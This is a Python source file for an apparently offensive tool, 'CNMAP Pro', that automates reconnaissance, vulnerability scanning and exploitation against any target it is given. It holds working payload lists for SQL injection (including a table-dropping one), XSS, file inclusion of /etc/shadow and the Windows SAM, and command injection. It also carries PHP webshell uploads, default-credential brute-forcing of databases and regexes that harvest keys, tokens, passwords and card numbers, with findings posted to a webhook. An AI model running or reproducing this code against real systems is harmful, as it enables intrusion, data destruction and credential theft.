#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
==================================================
CNMAP Pro v4.0 - "FULL MEAL DEAL" EDITION
-------------------------------------------------------------------
Author: Nepalese-Noob
Version: 4.0.0 (The Complete Package)
===================================================================
[+] 100% Automated Security Audit Suite
[+] FULL AUTO: Recon -> Vuln Scan -> Exploit -> Report
[+] Real-time webhook notifications
[+] Auto-save all findings to multiple formats
===================================================================
==================================================
"""

import shutil
import signal
import os
import sys
import re
import time
import json
import socket
import random
import string
import hashlib
import threading
import subprocess
import concurrent.futures
from datetime import datetime
from pathlib import Path
from urllib.parse import urlparse, urljoin, quote_plus, unquote
from collections import defaultdict
import base64
import pickle
import sqlite3
import csv
import logging

# Web & Networking
try:
    import requests
    from bs4 import BeautifulSoup
    import paramiko
    from ftplib import FTP
    import dns.resolver
    import whois
    import shodan
except ImportError:
    pass

# GUI
try:
    import tkinter as tk
    from tkinter import ttk, messagebox, filedialog, scrolledtext
    import tkinter.font as tkFont
except:
    pass

# ===================================================================
# [+] AUTO EXPLOIT ENGINE WITH FULL SENSITIVE DATA EXTRACTION
# ===================================================================

class AutoExploitEngine:
    """Advanced AI-powered exploitation engine with full automation"""
    
    def __init__(self, webhook_url=None):
        self.target = None
        self.target_ip = None
        self.ports = []
        self.services = {}
        self.vulnerabilities = []
        self.credentials = []
        self.webshells = []
        self.db_dumps = []
        self.shells = []
        self.sensitive_files = []
        self.api_keys = []
        self.tokens = []
        self.email_addresses = []
        self.phone_numbers = []
        self.credit_cards = []
        self.ips = []
        self.domains = []
        self.config_files = []
        self.backup_files = []
        self.log_files = []
        
        # Webhook for notifications
        self.webhook_url = webhook_url
        
        # Auto-save storage
        self.result_storage = {
            'vulnerabilities': [],
            'credentials': [],
            'sensitive_data': [],
            'shells': [],
            'webshells': [],
            'db_dumps': [],
            'system_info': [],
            'network_info': []
        }
        
        # Wordlists
        self.username_wordlist = ['admin', 'root', 'user', 'test', 'guest', 'manager', 'admin1', 'oracle', 'postgres', 'mysql', 'debian', 'ubuntu', 'centos']
        self.password_wordlist = ['admin', 'password', '123456', 'root', 'toor', 'qwerty', 'pass123', '123456789', '12345678', 'password123', 'admin123', 'root123']
        self.dir_wordlist = ['admin', 'backup', 'uploads', 'images', 'css', 'js', 'config', 'include', 'wp-admin', 'wp-includes', 'phpmyadmin', 'phpinfo', 'api', 'v1', 'v2', 'old', 'new', 'test', 'dev', 'staging']
        self.lfi_payloads = [
            '../../../../etc/passwd',
            '../../../../etc/shadow',
            '../../../../etc/hosts',
            '../../../../etc/hostname',
            '../../../../etc/issue',
            '../../../../proc/self/environ',
            '../../../../proc/self/cmdline',
            '../../../../proc/self/status',
            'C:\\Windows\\win.ini',
            'C:\\Windows\\System32\\drivers\\etc\\hosts',
            'C:\\Windows\\System32\\config\\sam',
            'C:\\Windows\\System32\\config\\system',
            '/var/log/apache2/access.log',
            '/var/log/nginx/access.log',
            '/var/log/mysql/mysql.log',
            '/var/log/syslog',
            '/var/log/auth.log'
        ]
        self.rce_payloads = [
            ';id',
            '|id',
            '&&id',
            '||id',
            '`id`',
            '$(id)',
            ';whoami',
            '|whoami',
            '&&whoami',
            '||whoami',
            '`whoami`',
            '$(whoami)',
            ';uname -a',
            '|uname -a',
            '&&uname -a',
            '||uname -a',
            '`uname -a`',
            '$(uname -a)'
        ]
        
        # Sensitive data patterns
        self.sensitive_patterns = {
            'API_KEY': re.compile(r'(api[_\-.]?key|apikey|api_key)\s*[:=]\s*["\']?([a-zA-Z0-9\-_]{16,64})["\']?', re.IGNORECASE),
            'AWS_KEY': re.compile(r'(AKIA[0-9A-Z]{16})'),
            'SECRET_KEY': re.compile(r'(secret[_\-.]?key|secretkey)\s*[:=]\s*["\']?([a-zA-Z0-9\-_]{16,64})["\']?', re.IGNORECASE),
            'PASSWORD': re.compile(r'(password|passwd|pwd)\s*[:=]\s*["\']?([^"\'\s]{6,})["\']?', re.IGNORECASE),
            'TOKEN': re.compile(r'(token|access_token|bearer)\s*[:=]\s*["\']?([a-zA-Z0-9\-_.]{16,})["\']?', re.IGNORECASE),
            'EMAIL': re.compile(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}'),
            'PHONE': re.compile(r'(\+\d{1,3}[-.\s]?)?\(?\d{3}\)?[-.\s]?\d{3}[-.\s]?\d{4}'),
            'CREDIT_CARD': re.compile(r'\b(?:\d{4}[-.\s]?){3}\d{4}\b'),
            'IP_ADDRESS': re.compile(r'\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b'),
            'DOMAIN': re.compile(r'\b(?:[a-zA-Z0-9-]+\.)+[a-zA-Z]{2,}\b'),
            'JWT': re.compile(r'eyJ[a-zA-Z0-9\-_]+\.[a-zA-Z0-9\-_]+\.[a-zA-Z0-9\-_]+'),
            'SSH_KEY': re.compile(r'-----BEGIN (RSA|DSA|EC|OPENSSH) PRIVATE KEY-----'),
            'GITHUB_TOKEN': re.compile(r'(ghp|gho|ghu|ghs|ghr)_[a-zA-Z0-9]{36,}'),
            'SLACK_TOKEN': re.compile(r'xox[baprs]-[a-zA-Z0-9]{10,}'),
            'STRIPE_KEY': re.compile(r'(sk|pk)_(test|live)_[a-zA-Z0-9]{24,}'),
            'DATABASE_URL': re.compile(r'(postgresql|mysql|mongodb|redis|sqlite)://[^\s"\']+'),
        }
        
        # Colors for output
        self.RED = '\033[91m'
        self.GREEN = '\033[92m'
        self.YELLOW = '\033[93m'
        self.BLUE = '\033[94m'
        self.PURPLE = '\033[95m'
        self.CYAN = '\033[96m'
        self.WHITE = '\033[97m'
        self.BOLD = '\033[1m'
        self.END = '\033[0m'
        
        # Setup logging
        self._setup_logging()
        
        # Create results directory
        self.results_dir = Path(f"results_{datetime.now().strftime('%Y%m%d_%H%M%S')}")
        self.results_dir.mkdir(exist_ok=True)
        
    def _setup_logging(self):
        """Setup logging system"""
        log_file = f"cnmap_pro_{datetime.now().strftime('%Y%m%d')}.log"
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(log_file),
                logging.StreamHandler()
            ]
        )
        self.logger = logging.getLogger(__name__)
        
    def _send_webhook(self, data):
        """Send notification to webhook"""
        if not self.webhook_url:
            return
            
        try:
            payload = {
                'type': 'CNMAP_Pro_Alert',
                'timestamp': datetime.now().isoformat(),
                'target': self.target,
                'data': data
            }
            requests.post(self.webhook_url, json=payload, timeout=5)
        except:
            pass
        
    def _auto_save(self, data_type, data):
        """Auto-save findings to multiple formats"""
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        
        # Save to JSON
        json_file = self.results_dir / f"{data_type}_{timestamp}.json"
        with open(json_file, 'w') as f:
            json.dump(data, f, indent=2, default=str)
            
        # Save to CSV
        csv_file = self.results_dir / f"{data_type}_{timestamp}.csv"
        if isinstance(data, list) and data:
            import csv
            with open(csv_file, 'w', newline='') as f:
                if isinstance(data[0], dict):
                    writer = csv.DictWriter(f, fieldnames=data[0].keys())
                    writer.writeheader()
                    writer.writerows(data)
                else:
                    writer = csv.writer(f)
                    writer.writerows([item] for item in data)
        
        # Save to SQLite
        db_file = self.results_dir / "findings.db"
        conn = sqlite3.connect(db_file)
        cursor = conn.cursor()
        
        # Create tables if they don't exist
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS findings (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                type TEXT,
                data TEXT,
                target TEXT,
                timestamp TEXT
            )
        ''')
        
        cursor.execute('''
            INSERT INTO findings (type, data, target, timestamp)
            VALUES (?, ?, ?, ?)
        ''', (data_type, json.dumps(data, default=str), self.target, timestamp))
        
        conn.commit()
        conn.close()
        
        # Save to text file
        txt_file = self.results_dir / f"{data_type}_{timestamp}.txt"
        with open(txt_file, 'w') as f:
            f.write(f"=== {data_type.upper()} - {timestamp} ===\n")
            f.write(f"Target: {self.target}\n\n")
            if isinstance(data, list):
                for item in data:
                    f.write(f"{item}\n")
            else:
                f.write(f"{data}\n")
        
        self.logger.info(f"Auto-saved {data_type} to {self.results_dir}")
        self._send_webhook({'type': data_type, 'count': len(data) if isinstance(data, list) else 1})
        
    def _extract_sensitive_data(self, text, source):
        """Extract all sensitive data from text"""
        found = []
        
        for pattern_name, pattern in self.sensitive_patterns.items():
            matches = pattern.findall(text)
            for match in matches:
                if isinstance(match, tuple):
                    for m in match:
                        if m and len(m) > 3:  # Filter out empty strings
                            sensitive = {
                                'type': pattern_name,
                                'value': m,
                                'source': source,
                                'timestamp': datetime.now().isoformat()
                            }
                            found.append(sensitive)
                            self.sensitive_files.append(sensitive)
                else:
                    if match and len(match) > 3:
                        sensitive = {
                            'type': pattern_name,
                            'value': match,
                            'source': source,
                            'timestamp': datetime.now().isoformat()
                        }
                        found.append(sensitive)
                        self.sensitive_files.append(sensitive)
        
        return found

    # ================================================================
    # [+] PHASE 1: AUTOMATIC RECONNAISSANCE
    # ================================================================
    
    def phase1_recon(self, target):
        """Full automatic reconnaissance with sensitive data extraction"""
        print(f"\n{self.CYAN}{'='*60}{self.END}")
        print(f"{self.BOLD}{self.PURPLE}[+] PHASE 1: AUTOMATIC RECONNAISSANCE{self.END}")
        print(f"{self.CYAN}{'='*60}{self.END}")
        
        self.target = target
        self.result_storage['system_info'].append({'target': target, 'timestamp': datetime.now().isoformat()})
        
        # Step 1: Resolve to IP
        print(f"{self.YELLOW}[*] Resolving target...{self.END}")
        try:
            self.target_ip = socket.gethostbyname(target)
            print(f"{self.GREEN}[+] IP Address: {self.target_ip}{self.END}")
            self.result_storage['network_info'].append({'ip': self.target_ip})
        except:
            self.target_ip = target
            print(f"{self.YELLOW}[!] Using target as IP: {target}{self.END}")
        
        # Step 2: Whois lookup
        print(f"{self.YELLOW}[*] Whois lookup...{self.END}")
        try:
            w = whois.whois(target)
            whois_data = {
                'registrar': w.registrar,
                'creation_date': str(w.creation_date),
                'expiration_date': str(w.expiration_date),
                'name_servers': w.name_servers
            }
            print(f"{self.GREEN}[+] Whois: {w.registrar} | {w.creation_date}{self.END}")
            self.result_storage['system_info'].append(whois_data)
            self._auto_save('whois', whois_data)
        except Exception as e:
            self.logger.warning(f"Whois failed: {e}")
        
        # Step 3: DNS enumeration
        print(f"{self.YELLOW}[*] DNS enumeration...{self.END}")
        dns_records = {}
        try:
            for record in ['A', 'MX', 'NS', 'TXT', 'CNAME', 'AAAA', 'SOA']:
                try:
                    answers = dns.resolver.resolve(target, record)
                    dns_records[record] = [str(rdata) for rdata in answers]
                    for rdata in answers:
                        print(f"{self.GREEN}[+] {record}: {rdata}{self.END}")
                except:
                    pass
            self.result_storage['network_info'].append({'dns': dns_records})
            self._auto_save('dns_records', dns_records)
        except Exception as e:
            self.logger.warning(f"DNS enumeration failed: {e}")
        
        # Step 4: Subdomain discovery
        print(f"{self.YELLOW}[*] Subdomain discovery...{self.END}")
        subdomains = ['www', 'mail', 'ftp', 'admin', 'dev', 'test', 'backup', 'api', 'cdn', 
                      'static', 'media', 'blog', 'shop', 'store', 'app', 'beta', 'staging', 
                      'demo', 'wiki', 'forum', 'support', 'help', 'docs', 'download', 'cloud',
                      'portal', 'dashboard', 'console', 'manage', 'monitor', 'status']
        found_subdomains = []
        with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
            futures = {executor.submit(self._check_subdomain, target, sub): sub for sub in subdomains}
            for future in concurrent.futures.as_completed(futures):
                result = future.result()
                if result:
                    found_subdomains.append(result)
                    print(f"{self.GREEN}[+] Found subdomain: {result}{self.END}")
        
        if found_subdomains:
            self.result_storage['network_info'].append({'subdomains': found_subdomains})
            self._auto_save('subdomains', found_subdomains)
        
        # Step 5: Nmap Full Scan
        print(f"{self.YELLOW}[*] Running full Nmap scan (this may take 5-10 minutes)...{self.END}")
        self._run_nmap_scan()
        
        # Step 6: Service detection
        print(f"{self.YELLOW}[*] Detecting services on open ports...{self.END}")
        self._detect_services()
        
        # Step 7: Shodan lookup (if API key available)
        self._shodan_lookup()
        
        # Auto-save recon data
        recon_data = {
            'target': target,
            'ip': self.target_ip,
            'ports': self.ports,
            'services': self.services,
            'subdomains': found_subdomains,
            'dns': dns_records
        }
        self._auto_save('reconnaissance', recon_data)
        
        return self.ports, self.services
    
    def _check_subdomain(self, domain, sub):
        """Check if subdomain exists"""
        try:
            sub_target = f"{sub}.{domain}"
            ip = socket.gethostbyname(sub_target)
            return f"{sub_target} -> {ip}"
        except:
            return None
    
    def _shodan_lookup(self):
        """Query Shodan for additional information"""
        try:
            shodan_api_key = os.environ.get('SHODAN_API_KEY', '')
            if shodan_api_key:
                api = shodan.Shodan(shodan_api_key)
                host = api.host(self.target_ip)
                print(f"{self.GREEN}[+] Shodan: {host.get('org', 'N/A')} | {host.get('country', 'N/A')}{self.END}")
                
                # Extract Shodan data
                shodan_data = {
                    'org': host.get('org', ''),
                    'country': host.get('country', ''),
                    'os': host.get('os', ''),
                    'ports': host.get('ports', []),
                    'vulns': host.get('vulns', [])
                }
                self.result_storage['system_info'].append({'shodan': shodan_data})
                self._auto_save('shodan', shodan_data)
        except:
            pass
    
    def _run_nmap_scan(self):
        """Run comprehensive Nmap scan"""
        try:
            cmd = ['nmap', '-sV', '-sC', '-O', '-A', '-p-', '--min-rate=1000', self.target_ip]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=600)
            
            # Parse output
            for line in result.stdout.split('\n'):
                if '/tcp' in line and 'open' in line:
                    parts = line.split()
                    port = parts[0].split('/')[0]
                    service = parts[2] if len(parts) > 2 else 'unknown'
                    self.ports.append(port)
                    self.services[port] = service
                    print(f"{self.GREEN}[+] Port {port}: {service}{self.END}")
                    
                if 'OS details' in line:
                    print(f"{self.CYAN}[+] OS: {line}{self.END}")
                    
        except subprocess.TimeoutExpired:
            print(f"{self.RED}[!] Nmap scan timed out, using quick scan{self.END}")
            self._run_quick_scan()
        except Exception as e:
            print(f"{self.RED}[!] Nmap error: {e}{self.END}")
            self._run_quick_scan()
    
    def _run_quick_scan(self):
        """Quick fallback scan"""
        common_ports = ['21', '22', '23', '25', '53', '80', '110', '111', '135', '139', '143', '443', '445', '993', '995', '1723', '3306', '3389', '5900', '8080', '8443', '27017', '6379', '9200']
        for port in common_ports:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((self.target_ip, int(port)))
            if result == 0:
                self.ports.append(port)
                self.services[port] = 'unknown'
                print(f"{self.GREEN}[+] Port {port}: open{self.END}")
            sock.close()
    
    def _detect_services(self):
        """Detect service versions and extract info"""
        for port in self.ports:
            service = self.services.get(port, 'unknown')
            
            # Web services
            if port in ['80', '443', '8080', '8443', '8000', '3000', '5000', '7000', '9000']:
                protocol = 'https' if port in ['443', '8443'] else 'http'
                url = f"{protocol}://{self.target}:{port}"
                try:
                    response = requests.get(url, timeout=5, verify=False)
                    server = response.headers.get('Server', 'unknown')
                    print(f"{self.GREEN}[+] Web server on {port}: {server}{self.END}")
                    
                    # Extract sensitive data from headers
                    headers_text = str(response.headers)
                    sensitive = self._extract_sensitive_data(headers_text, f"headers_{port}")
                    if sensitive:
                        self._auto_save('sensitive_headers', sensitive)
                    
                    # Detect CMS
                    cms = self._detect_cms(url, response)
                    
                    # Extract HTML for sensitive data
                    html_sensitive = self._extract_sensitive_data(response.text, f"html_{port}")
                    if html_sensitive:
                        self._auto_save('sensitive_html', html_sensitive)
                    
                    # Save HTML for analysis
                    html_file = self.results_dir / f"page_{port}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.html"
                    with open(html_file, 'w', encoding='utf-8') as f:
                        f.write(response.text)
                    
                except Exception as e:
                    self.logger.warning(f"Web service detection failed on {port}: {e}")
            
            # SSH
            elif port == '22':
                self._ssh_service_detection()
            
            # FTP
            elif port == '21':
                self._ftp_service_detection()
            
            # Database ports
            elif port in ['3306', '5432', '1433', '27017', '6379', '9200']:
                self._db_service_detection(port)
    
    def _ssh_service_detection(self):
        """Detect SSH service and try to extract banner"""
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(self.target, port=22, timeout=5)
            print(f"{self.GREEN}[+] SSH service detected on port 22{self.END}")
            ssh.close()
        except Exception as e:
            self.logger.warning(f"SSH detection failed: {e}")
    
    def _ftp_service_detection(self):
        """Detect FTP service"""
        try:
            ftp = FTP(self.target)
            ftp.login()
            print(f"{self.GREEN}[+] FTP anonymous login possible!{self.END}")
            
            # List files
            try:
                files = ftp.nlst()
                print(f"{self.GREEN}[+] FTP files: {files}{self.END}")
                self.result_storage['sensitive_data'].append({'ftp_files': files})
                self._auto_save('ftp_files', files)
            except:
                pass
            
            ftp.quit()
        except Exception as e:
            self.logger.warning(f"FTP detection failed: {e}")
    
    def _db_service_detection(self, port):
        """Detect database service"""
        db_types = {
            '3306': 'MySQL',
            '5432': 'PostgreSQL',
            '1433': 'MSSQL',
            '27017': 'MongoDB',
            '6379': 'Redis',
            '9200': 'Elasticsearch'
        }
        
        db_type = db_types.get(port, 'Unknown')
        print(f"{self.YELLOW}[*] Detected {db_type} on port {port}{self.END}")
        
        # Try to connect with default credentials
        default_creds = {
            'MySQL': [('root', ''), ('root', 'root'), ('root', 'password')],
            'PostgreSQL': [('postgres', 'postgres'), ('postgres', ''), ('admin', 'admin')],
            'MSSQL': [('sa', 'sa'), ('sa', ''), ('admin', 'admin')],
            'MongoDB': [('admin', 'admin'), ('root', 'root'), ('', '')],
            'Redis': [('', ''), ('default', '')],
            'Elasticsearch': [('', ''), ('elastic', 'changeme')]
        }
        
        creds = default_creds.get(db_type, [])
        for user, passwd in creds:
            try:
                if port == '3306':
                    try:
                        import pymysql
                        conn = pymysql.connect(host=self.target, user=user, password=passwd, timeout=3)
                        print(f"{self.RED}? {db_type} credentials: {user}:{passwd}{self.END}")
                        self.credentials.append(f"{db_type}:{user}:{passwd}")
                        self._auto_save('db_credentials', {'type': db_type, 'user': user, 'password': passwd})
                        conn.close()
                        return
                    except:
                        pass
                elif port == '5432':
                    try:
                        import psycopg2
                        conn = psycopg2.connect(host=self.target, user=user, password=passwd, timeout=3)
                        print(f"{self.RED}? {db_type} credentials: {user}:{passwd}{self.END}")
                        self.credentials.append(f"{db_type}:{user}:{passwd}")
                        self._auto_save('db_credentials', {'type': db_type, 'user': user, 'password': passwd})
                        conn.close()
                        return
                    except:
                        pass
                elif port == '6379':
                    try:
                        import redis
                        r = redis.Redis(host=self.target, password=passwd, decode_responses=True)
                        r.ping()
                        print(f"{self.RED}? Redis credentials found: {passwd}{self.END}")
                        self.credentials.append(f"Redis: {passwd}")
                        self._auto_save('db_credentials', {'type': 'Redis', 'password': passwd})
                        return
                    except:
                        pass
            except:
                pass
    
    def _detect_cms(self, url, response):
        """Detect CMS from response and extract info"""
        cms_signatures = {
            'wordpress': ['wp-content', 'wp-admin', 'wp-includes', 'WordPress', 'wp-json'],
            'joomla': ['joomla', 'Joomla!', 'com_content', 'media/system'],
            'drupal': ['drupal', 'Drupal', 'sites/default', 'misc/drupal'],
            'magento': ['magento', 'Magento', 'skin/frontend', 'app/code'],
            'prestashop': ['prestashop', 'PrestaShop', 'modules/', 'controllers/'],
            'shopify': ['shopify', 'Shopify', 'cdn.shopify.com'],
            'laravel': ['laravel', 'Laravel', 'vendor/laravel'],
            'django': ['django', 'Django', 'admin/'],
            'rails': ['rails', 'Rails', 'assets/'],
            'react': ['react', 'React', 'static/js'],
            'vue': ['vue', 'Vue', 'vue.js']
        }
        
        detected = []
        for cms, signatures in cms_signatures.items():
            for sig in signatures:
                if sig.lower() in response.text.lower():
                    print(f"{self.GREEN}[+] CMS detected: {cms.upper()}{self.END}")
                    detected.append(cms)
                    
                    # Extract version
                    version_pattern = re.compile(f'{cms}[\\s/_-]+v?([\\d.]+)', re.IGNORECASE)
                    versions = version_pattern.findall(response.text)
                    if versions:
                        print(f"{self.GREEN}[+] {cms} Version: {versions[0]}{self.END}")
                    
                    self.result_storage['system_info'].append({'cms': cms, 'version': versions[0] if versions else None})
                    self._auto_save('cms_detection', {'cms': cms, 'version': versions[0] if versions else None})
                    break
        
        return detected[0] if detected else None
    
    # ================================================================
    # [+] PHASE 2: VULNERABILITY SCANNING WITH AUTO-EXPLOIT
    # ================================================================
    
    def phase2_vuln_scan(self):
        """Full vulnerability scanning with immediate exploitation attempts"""
        print(f"\n{self.CYAN}{'='*60}{self.END}")
        print(f"{self.BOLD}{self.PURPLE}[+] PHASE 2: VULNERABILITY SCANNING{self.END}")
        print(f"{self.CYAN}{'='*60}{self.END}")
        
        for port in self.ports:
            service = self.services.get(port, 'unknown')
            
            # Web vulnerabilities
            if port in ['80', '443', '8080', '8443', '8000', '3000', '5000']:
                protocol = 'https' if port in ['443', '8443'] else 'http'
                url = f"{protocol}://{self.target}:{port}"
                print(f"{self.YELLOW}[*] Scanning web service on {port}...{self.END}")
                self._scan_web_vulns(url)
            
            # SSH vulnerabilities
            elif port == '22':
                self._scan_ssh_vulns()
            
            # FTP vulnerabilities
            elif port == '21':
                self._scan_ftp_vulns()
            
            # Database ports
            elif port in ['3306', '5432', '1433', '27017', '6379']:
                self._scan_db_vulns(port)
    
    def _scan_web_vulns(self, url):
        """Scan web vulnerabilities and auto-exploit"""
        
        # 1. SQL Injection
        print(f"{self.YELLOW}[*] Testing SQL Injection...{self.END}")
        self._test_sqli(url)
        
        # 2. XSS
        print(f"{self.YELLOW}[*] Testing XSS...{self.END}")
        self._test_xss(url)
        
        # 3. LFI/RFI
        print(f"{self.YELLOW}[*] Testing LFI/RFI...{self.END}")
        self._test_lfi(url)
        
        # 4. RCE
        print(f"{self.YELLOW}[*] Testing RCE...{self.END}")
        self._test_rce(url)
        
        # 5. Directory enumeration
        print(f"{self.YELLOW}[*] Directory enumeration...{self.END}")
        dirs = self._enumerate_dirs(url)
        
        # 6. File upload
        print(f"{self.YELLOW}[*] Testing file upload...{self.END}")
        self._test_file_upload(url)
        
        # 7. SQLMap full automation
        print(f"{self.YELLOW}[*] Running SQLMap deep scan...{self.END}")
        self._run_sqlmap(url)
        
        # 8. Common configuration files
        print(f"{self.YELLOW}[*] Looking for configuration files...{self.END}")
        self._find_config_files(url)
        
        # 9. Backup files
        print(f"{self.YELLOW}[*] Looking for backup files...{self.END}")
        self._find_backup_files(url)
        
        # 10. Log files
        print(f"{self.YELLOW}[*] Looking for log files...{self.END}")
        self._find_log_files(url)
    
    def _test_sqli(self, url):
        """Test SQL injection with auto-exploit"""
        sqli_payloads = [
            ("' OR '1'='1", "Basic OR"),
            ("' OR 1=1-- -", "MySQL comment"),
            ("' OR 1=1#", "MySQL hash"),
            ("' UNION SELECT NULL-- -", "UNION based"),
            ("' AND SLEEP(5)-- -", "Time based"),
            ("' OR SLEEP(5)#", "Time based OR"),
            ("' OR 1=1 LIMIT 1-- -", "LIMIT bypass"),
            ("' OR 1=1 AND 1=1-- -", "AND bypass"),
            ("'; DROP TABLE users-- -", "Destructive"),
            ("' UNION SELECT username,password FROM users-- -", "UNION extract")
        ]
        
        found_vulns = []
        for payload, desc in sqli_payloads:
            try:
                test_url = f"{url}?id={payload}"
                response = requests.get(test_url, timeout=5)
                
                if "mysql" in response.text.lower() or "sql" in response.text.lower() or "error" in response.text.lower():
                    vuln = {
                        'type': 'SQL Injection',
                        'url': test_url,
                        'payload': payload,
                        'description': desc,
                        'severity': 'Critical',
                        'timestamp': datetime.now().isoformat()
                    }
                    self.vulnerabilities.append(vuln)
                    self.result_storage['vulnerabilities'].append(vuln)
                    found_vulns.append(vuln)
                    print(f"{self.RED}[?] SQL Injection found: {test_url}{self.END}")
                    
                    # Auto-save
                    self._auto_save('sqli_finding', vuln)
                    
                    # Try to exploit immediately
                    self._exploit_sqli(vuln)
                    return
            except:
                pass
        
        if found_vulns:
            self._auto_save('sqli_findings', found_vulns)
    
    def _test_xss(self, url):
        """Test XSS with auto-exploit"""
        xss_payloads = [
            ("<script>alert('XSS')</script>", "Basic XSS"),
            ("<img src=x onerror=alert('XSS')>", "Image XSS"),
            ("<body onload=alert('XSS')>", "Body XSS"),
            ("javascript:alert('XSS')", "JavaScript XSS"),
            ("<svg/onload=alert('XSS')>", "SVG XSS"),
            ("<input onfocus=alert('XSS') autofocus>", "Input XSS"),
            ("<details/open/ontoggle=alert('XSS')>", "Details XSS"),
            ("<marquee onstart=alert('XSS')>", "Marquee XSS"),
            ("<a href='javascript:alert(1)'>Click</a>", "Link XSS"),
            ("<iframe src='javascript:alert(1)'></iframe>", "iFrame XSS")
        ]
        
        found_vulns = []
        for payload, desc in xss_payloads:
            try:
                test_url = f"{url}?q={payload}"
                response = requests.get(test_url, timeout=5)
                
                if payload in response.text:
                    vuln = {
                        'type': 'XSS',
                        'url': test_url,
                        'payload': payload,
                        'description': desc,
                        'severity': 'High',
                        'timestamp': datetime.now().isoformat()
                    }
                    self.vulnerabilities.append(vuln)
                    self.result_storage['vulnerabilities'].append(vuln)
                    found_vulns.append(vuln)
                    print(f"{self.RED}[?] XSS found: {test_url}{self.END}")
                    self._auto_save('xss_finding', vuln)
                    return
            except:
                pass
        
        if found_vulns:
            self._auto_save('xss_findings', found_vulns)
    
    def _test_lfi(self, url):
        """Test LFI/RFI with auto-exploit"""
        for payload in self.lfi_payloads:
            try:
                test_url = f"{url}?file={payload}"
                response = requests.get(test_url, timeout=5)
                
                if "root:" in response.text or "Windows" in response.text or "Linux" in response.text or "ubuntu" in response.text.lower():
                    vuln = {
                        'type': 'LFI',
                        'url': test_url,
                        'payload': payload,
                        'severity': 'High',
                        'timestamp': datetime.now().isoformat()
                    }
                    self.vulnerabilities.append(vuln)
                    self.result_storage['vulnerabilities'].append(vuln)
                    print(f"{self.RED}[?] LFI found: {test_url}{self.END}")
                    
                    # Extract sensitive data from LFI
                    sensitive = self._extract_sensitive_data(response.text, f"lfi_{payload}")
                    if sensitive:
                        self._auto_save('lfi_data', sensitive)
                    
                    # Auto-save
                    self._auto_save('lfi_finding', vuln)
                    
                    # Try to exploit
                    self._exploit_lfi(vuln)
                    return
            except:
                pass
    
    def _test_rce(self, url):
        """Test RCE with auto-exploit"""
        for payload in self.rce_payloads:
            try:
                test_url = f"{url}?cmd={payload}"
                response = requests.get(test_url, timeout=5)
                
                if "uid=" in response.text or "USER" in response.text or "root" in response.text.lower():
                    vuln = {
                        'type': 'RCE',
                        'url': test_url,
                        'payload': payload,
                        'severity': 'Critical',
                        'timestamp': datetime.now().isoformat()
                    }
                    self.vulnerabilities.append(vuln)
                    self.result_storage['vulnerabilities'].append(vuln)
                    print(f"{self.RED}[?] RCE found: {test_url}{self.END}")
                    
                    # Extract system info
                    system_info = {
                        'output': response.text[:1000],
                        'payload': payload
                    }
                    self._auto_save('rce_output', system_info)
                    
                    # Try to get shell
                    self._exploit_rce(vuln)
                    return
            except:
                pass
    
    def _enumerate_dirs(self, url):
        """Enumerate directories and look for sensitive files"""
        found_dirs = []
        sensitive_dirs = []
        
        with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
            futures = {executor.submit(self._check_dir, url, dir): dir for dir in self.dir_wordlist}
            for future in concurrent.futures.as_completed(futures):
                result = future.result()
                if result:
                    found_dirs.append(result)
                    print(f"{self.GREEN}[+] Found directory: {result}{self.END}")
                    
                    # Check if directory contains sensitive files
                    if any(s in result.lower() for s in ['admin', 'config', 'backup', 'log', 'db', 'sql', 'password', 'secret']):
                        sensitive_dirs.append(result)
        
        if sensitive_dirs:
            self.result_storage['sensitive_data'].append({'sensitive_dirs': sensitive_dirs})
            self._auto_save('sensitive_dirs', sensitive_dirs)
        
        return found_dirs
    
    def _check_dir(self, url, dir_name):
        """Check if directory exists"""
        try:
            test_url = f"{url}/{dir_name}"
            response = requests.get(test_url, timeout=3)
            if response.status_code in [200, 403]:
                return test_url
        except:
            pass
        return None
    
    def _test_file_upload(self, url):
        """Test file upload vulnerability"""
        upload_urls = [
            f"{url}/upload",
            f"{url}/uploads",
            f"{url}/fileupload",
            f"{url}/admin/upload",
            f"{url}/api/upload",
            f"{url}/upload.php",
            f"{url}/upload.aspx",
            f"{url}/upload.do"
        ]
        
        webshells = [
            "<?php echo system($_GET['cmd']); ?>",
            "<?php eval($_POST['cmd']); ?>",
            "<?php echo shell_exec($_GET['cmd']); ?>",
            "<?php passthru($_GET['cmd']); ?>",
            "<?php exec($_GET['cmd']); ?>"
        ]
        
        for upload_url in upload_urls:
            for shell in webshells:
                try:
                    files = {
                        'file': ('shell.php', shell, 'application/x-php'),
                        'upload_file': ('shell.php', shell, 'application/x-php')
                    }
                    response = requests.post(upload_url, files=files, timeout=5)
                    
                    if "success" in response.text.lower() or "uploaded" in response.text.lower():
                        vuln = {
                            'type': 'File Upload',
                            'url': upload_url,
                            'payload': 'shell.php',
                            'severity': 'Critical',
                            'timestamp': datetime.now().isoformat()
                        }
                        self.vulnerabilities.append(vuln)
                        self.result_storage['vulnerabilities'].append(vuln)
                        print(f"{self.RED}[?] File upload found: {upload_url}{self.END}")
                        self._auto_save('file_upload_finding', vuln)
                        
                        # Try to exploit
                        self._exploit_upload(vuln)
                        return
                except:
                    pass
    
    def _find_config_files(self, url):
        """Find configuration files"""
        config_patterns = [
            '.env', '.env.local', '.env.production', '.env.development',
            'config.php', 'config.inc.php', 'settings.py', 'settings.cfg',
            'application.properties', 'application.yml', 'application.yaml',
            'web.config', 'app.config', 'App.config',
            'database.yml', 'database.json', 'db_config.php',
            'wp-config.php', 'wp-config-sample.php',
            'configuration.php', 'config.php.bak', 'config.php~',
            '.htaccess', '.htpasswd', '.gitignore', 'Dockerfile',
            'docker-compose.yml', 'docker-compose.yaml',
            'package.json', 'composer.json', 'Gemfile', 'requirements.txt'
        ]
        
        found_configs = []
